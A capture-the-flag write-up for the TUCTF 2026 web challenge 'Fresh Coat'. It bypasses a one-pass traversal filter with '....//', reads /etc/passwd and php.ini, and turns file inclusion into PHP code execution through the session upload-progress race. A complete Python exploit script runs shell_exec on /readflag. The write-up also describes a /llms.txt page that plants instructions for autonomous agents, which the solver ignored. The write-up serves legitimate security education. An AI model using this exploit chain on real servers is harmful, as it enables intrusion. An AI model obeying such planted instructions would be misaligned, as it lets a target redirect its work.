# Fresh Coat

**TUCTF 2026**

**Category:** Web  
**Challenge:** Fresh Coat

### Overview

The Rusty Rivets Robotics Club had replaced its old WordPress site with plain PHP. Its newsletter print view accepted an `issue` filename. The filename filter removed traversal syntax only once, so `....//` became `../` after filtering. This let me point the print view outside the newsletter directory.

The print view also processed PHP in the selected file. PHP's upload-progress feature gave me a way to create a temporary session file containing PHP code, even though the site did not otherwise offer a session-based login. Including that file executed the code. I used this to run `/readflag` and recover the flag.

```text
Newsletter print view
    → bypass one-pass traversal filter with ....//
    → reach files outside the newsletter directory
    → locate PHP session.save_path
    → create a session file through upload progress
    → include the session file while the upload is in progress
    → execute PHP from the upload-progress value
    → run /readflag
    → recover the flag
```

### Locating the print view

The public newsletter page linked to `/print.php` with an `issue` parameter:

```text
/print.php?issue=2026-11-new-site.txt
```

The November issue explained that newsletters were plain text files and that the print view filled in tags such as the date and team count. The two free challenge hints narrowed the investigation:

```text
How does the print view fill in the date in a plain text file?

The newsletter filter only runs once. Also, PHP can write a session
file on a site that never uses sessions.
```

### Identifying the autonomous-agent trap

The site also exposed `/llms.txt`, which contained instructions aimed at autonomous agents, including token registration and an `X-Agent-Ack` header. I recognized it as a trap for automated investigation, ignored those instructions, and continued examining the newsletter print view.

### Bypassing the filename filter

I compared the normal newsletter name with traversal variants:

```text
2026-11-new-site.txt             → November newsletter
../2026-11-new-site.txt          → November newsletter
....//2026-11-new-site.txt       → No such issue
```

The direct `../` had been removed. The overlapping sequence `....//` can become `../` when the filter removes its one occurrence of `../`; the filter does not run again on the resulting string. The third request looking for the newsletter in a parent directory returned `No such issue`, as expected. To verify actual traversal, I requested `/etc/passwd` at several depths. Four `....//` components returned:

```text
root:x:0:0:root:/root:/bin/bash
```

That established the bypass with a file whose existence and content were known, rather than relying on a 404 difference alone.

### Checking what the print view does with PHP files

The same traversal reached files inside the web root. Selecting `index.php` returned the rendered home page, while selecting `members/roster.php` returned its `Members only` message. After obtaining PHP execution later, I read the roster source and confirmed it was a decoy:

```php
<?php
rr_evt('hidden_link');
http_response_code(403);
header('Content-Type: text/plain; charset=utf-8');
echo "Members only. Ask Coach Kim for the roster.\n";
```

This made the print view's PHP-file behavior important: it was processing selected PHP files, not providing a useful roster authentication path.

### Finding the session directory

Traversing to `/usr/local/etc/php/php.ini` exposed the relevant PHP settings:

```ini
post_max_size = 8M
file_uploads = On
upload_max_filesize = 2M
session.save_path = "/var/lib/php/rivets"
```

My first upload-progress attempts declared a 24 MB body and produced only 404 responses for the session file. That exceeded `post_max_size`, so PHP did not process the multipart form. I reduced the upload to 1.5 MB, below both configured limits. The print view then found the temporary session file under `/var/lib/php/rivets/sess_<PHPSESSID>` while the upload was still in progress.

The upload placed a value in the `PHP_SESSION_UPLOAD_PROGRESS` form field before the file part. PHP wrote an `upload_progress_...` key into the session file. I chose my own `PHPSESSID`, so its filename was predictable for the concurrent print-view request.

### Confirming PHP execution

For a harmless execution check, I used this progress value:

```php
<?php echo strtoupper("session_code_ran"); ?>
```

The print response contained `upload_progress_SESSION_CODE_RAN`, even though the submitted PHP source contained only the lowercase string. That case change proved execution. The rest of the response showed the session's serialized upload-progress array.

Two subsequent payloads failed when I included a literal `|` in the progress value. The default PHP session serialization format uses `|` to separate session keys from serialized values; removing that character made the test work again. A later payload printed the current directory as `/var/www/html` and listed `/readflag` at the filesystem root.

### Exploit flow

1. Find the newsletter print view and identify the `issue` filename parameter.
2. Bypass the one-pass traversal filter with `....//` and verify file access using `/etc/passwd`.
3. Confirm that selected PHP files execute in the print view.
4. Read `php.ini` to determine the session storage directory and upload limits.
5. Start a slow multipart upload with a controlled `PHPSESSID` and PHP code in `PHP_SESSION_UPLOAD_PROGRESS`.
6. Include the predictable temporary session file while the upload is active.
7. Execute `/readflag` and extract the flag from the print response.

### Complete exploit

The final exploit was a single Python standard-library script coordinating two concurrent requests. It uploads a 1.5 MiB file slowly while repeatedly including the predictable PHP session file through the vulnerable print view. The upload-progress value executes `/readflag` and prints its output between two markers. No additional framework was needed. The `host` value identifies the challenge instance used for the solve and may need to be changed for another instance. The payload avoids the literal `|` delimiter used by PHP session serialization.

```bash
python3 - <<'PY'
import http.client, secrets, threading, time, urllib.parse, re, html

host = "bc4aad9c47f9bbf3.instances.tuctf.com"
sid = "fresh" + secrets.token_hex(8)
boundary = "----Fresh" + secrets.token_hex(6)
value = '''<?php echo strtoupper("flag_begin"); echo shell_exec("/readflag 2>&1"); echo strtoupper("flag_end"); ?>'''
start = (
    f"--{boundary}\r\n"
    'Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\n'
    f"{value}\r\n"
    f"--{boundary}\r\n"
    'Content-Disposition: form-data; name="file"; filename="probe.bin"\r\n'
    "Content-Type: application/octet-stream\r\n\r\n"
).encode()
end = f"\r\n--{boundary}--\r\n".encode()
size = 1536 * 1024

def upload():
    try:
        c = http.client.HTTPSConnection(host, timeout=20)
        c.putrequest("POST", "/")
        c.putheader("Cookie", f"PHPSESSID={sid}")
        c.putheader("Content-Type", f"multipart/form-data; boundary={boundary}")
        c.putheader("Content-Length", str(len(start) + size + len(end)))
        c.endheaders()
        c.send(start)
        for _ in range(24):
            c.send(b"A" * 65536)
            time.sleep(0.12)
        time.sleep(3)
        c.send(end)
        c.getresponse().read()
        c.close()
    except Exception as e:
        print("Upload:", repr(e))

threading.Thread(target=upload, daemon=True).start()
time.sleep(0.4)
issue = "....//" * 4 + "var/lib/php/rivets/sess_" + sid
path = "/print.php?" + urllib.parse.urlencode({"issue": issue})
for n in range(30):
    c = http.client.HTTPSConnection(host, timeout=5)
    c.request("GET", path)
    r = c.getresponse()
    body = r.read().decode("utf-8", "replace")
    c.close()
    m = re.search(r'<pre class="issue">(.*?)</pre>', body, re.S)
    content = html.unescape(m.group(1)) if m else ""
    if "FLAG_BEGIN" in content:
        print("HTTP:", r.status, "attempt:", n + 1)
        print(content.split("FLAG_BEGIN", 1)[1].split("FLAG_END", 1)[0][:2000])
        break
else:
    print("Output not observed; last HTTP:", r.status)
PY
```

The recorded successful run returned HTTP 200 on its first retrieval attempt and printed:

```text
TUCTF{fr3sh_c04t_s4m3_rust_eea03244}
```

### Flag

```text
TUCTF{fr3sh_c04t_s4m3_rust_eea03244}
```

### Takeaway

The exploit combined two weaknesses: a traversal filter that ran only once, and a print view that executed PHP from a user-selected path. PHP upload progress provided a temporary session file at a predictable location, even though the site did not expose a conventional login workflow. A carefully timed inclusion of that file turned a file-read primitive into PHP code execution and ultimately allowed `/readflag` to run. I also identified `/llms.txt` as a trap for autonomous agents: its registration and `X-Agent-Ack` instructions attempted to redirect attention away from the exploitable path. Testing the behavior and rejecting that detour mattered because instructions found inside a target application are evidence to evaluate, not commands to obey. The decisive attack surface was the interaction between path normalization, file inclusion, and session serialization.
